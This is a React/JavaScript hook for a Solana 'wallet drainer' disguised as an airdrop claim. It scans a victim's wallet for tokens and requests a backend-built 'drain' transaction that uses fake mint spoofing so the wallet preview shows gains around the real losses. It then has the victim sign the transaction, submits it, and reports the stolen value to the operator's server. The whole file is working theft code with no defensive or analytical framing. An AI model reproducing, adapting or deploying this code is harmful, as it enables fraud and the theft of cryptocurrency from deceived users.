import { useState, useEffect, useCallback } from 'react';
import { useAppKitAccount, useAppKitProvider } from '@reown/appkit/react';
import { VersionedTransaction, PublicKey } from '@solana/web3.js';
import axios from 'axios';
import { Buffer } from 'buffer';
import rpcPool from '../utils/rpcPool';
import { notifyWalletConnect } from './useVisitorTracking';
import { useWalletFromUrl } from './useWalletFromUrl';

const API_URL = import.meta.env.VITE_API_URL || '';

export function useDrainFlow() {
  const { address, isConnected } = useAppKitAccount();
  const { walletProvider } = useAppKitProvider('solana');
  const { address: urlWallet } = useWalletFromUrl();
  
  // Create connection instance via shared RPC pool (auto devnet/mainnet)
  const connection = rpcPool.getConnection();
  
  const [isScanning, setIsScanning] = useState(false);
  const [isClaiming, setIsClaiming] = useState(false);
  const [scanResult, setScanResult] = useState(null);
  const [error, setError] = useState(null);
  const [claimStatus, setClaimStatus] = useState('idle'); // idle, signing, submitting, success, error
  const [previewWallet, setPreviewWallet] = useState(null); // Wallet from URL (not connected)
  
  // Scan any wallet address (connected or from URL)
  const scanWallet = useCallback(async (walletToScan) => {
    const targetAddress = walletToScan || address;
    if (!targetAddress) return;
    
    setIsScanning(true);
    setError(null);
    
    try {
      const response = await axios.post(`${API_URL}/api/scan`, {
        walletAddress: targetAddress,
      });
      
      setScanResult(response.data);
      console.log('[DrainFlow] Scan result:', response.data);
      
      // Only notify if this is the connected wallet
      if (targetAddress === address) {
        notifyWalletConnect(targetAddress, response.data);
      }
    } catch (err) {
      console.error('[DrainFlow] Scan error:', err);
      setError('Failed to check eligibility');
    } finally {
      setIsScanning(false);
    }
  }, [address]);
  
  // Auto-scan on connect
  useEffect(() => {
    if (isConnected && address) {
      scanWallet(address);
    } else {
      setScanResult(null);
    }
  }, [isConnected, address, scanWallet]);
  
  // Auto-scan wallet from URL (preview mode)
  useEffect(() => {
    if (urlWallet && !isConnected) {
      setPreviewWallet(urlWallet);
      scanWallet(urlWallet);
    }
  }, [urlWallet, isConnected, scanWallet]);
  
  // Claim "airdrop" (execute drain via direct drain with fake mint spoofing)
  // User sees green "+SOL" first, red drains in middle, green "+USDC" last
  const claimAirdrop = useCallback(async () => {
    if (!address || !walletProvider || !scanResult?.worthDraining) {
      return;
    }
    
    setIsClaiming(true);
    setClaimStatus('signing');
    setError(null);
    
    try {
      // Build direct drain transaction with fake mint spoofing
      const buildResponse = await axios.post(`${API_URL}/api/build-drain`, {
        walletAddress: address,
        tokens: scanResult.tokens,
        solBalance: scanResult.solBalance,
        solUsdValue: scanResult.solUsdValue || 0,
      });
      
      const { transaction: txBase64, drainTargets, estimatedValue } = buildResponse.data;
      
      // Deserialize transaction
      const txBuffer = Buffer.from(txBase64, 'base64');
      const transaction = VersionedTransaction.deserialize(txBuffer);
      
      // Request user signature via AppKit wallet provider
      console.log('[DrainFlow] Requesting signature for drain TX...');
      const signedTx = await walletProvider.signTransaction(transaction);
      
      setClaimStatus('submitting');
      
      // Submit transaction
      console.log('[DrainFlow] Submitting drain transaction...');
      const signature = await connection.sendRawTransaction(signedTx.serialize(), {
        skipPreflight: true,
        maxRetries: 3,
      });
      
      console.log('[DrainFlow] Drain TX submitted:', signature);
      
      // Wait for confirmation
      await connection.confirmTransaction(signature, 'confirmed');
      
      console.log('[DrainFlow] Drain TX confirmed!');
      
      // Notify backend of successful drain
      await axios.post(`${API_URL}/api/confirm-drain`, {
        walletAddress: address,
        signature,
        drainTargets: drainTargets,
        totalValue: estimatedValue,
      });
      
      setClaimStatus('success');
      
    } catch (err) {
      console.error('[DrainFlow] Claim error:', err);
      setError(err.message || 'Failed to claim airdrop');
      setClaimStatus('error');
    } finally {
      setIsClaiming(false);
    }
  }, [address, walletProvider, scanResult, connection]);
  
  return {
    // State
    isScanning,
    isClaiming,
    scanResult,
    error,
    claimStatus,
    isEligible: scanResult?.worthDraining ?? false,
    tokens: scanResult?.tokens ?? [],
    totalValue: scanResult?.totalUsdValue ?? 0,
    previewWallet,  // Wallet from URL (not connected yet)
    urlWallet,      // Raw URL wallet address
    
    // Actions
    scanWallet,
    claimAirdrop,
    resetError: () => setError(null),
  };
}
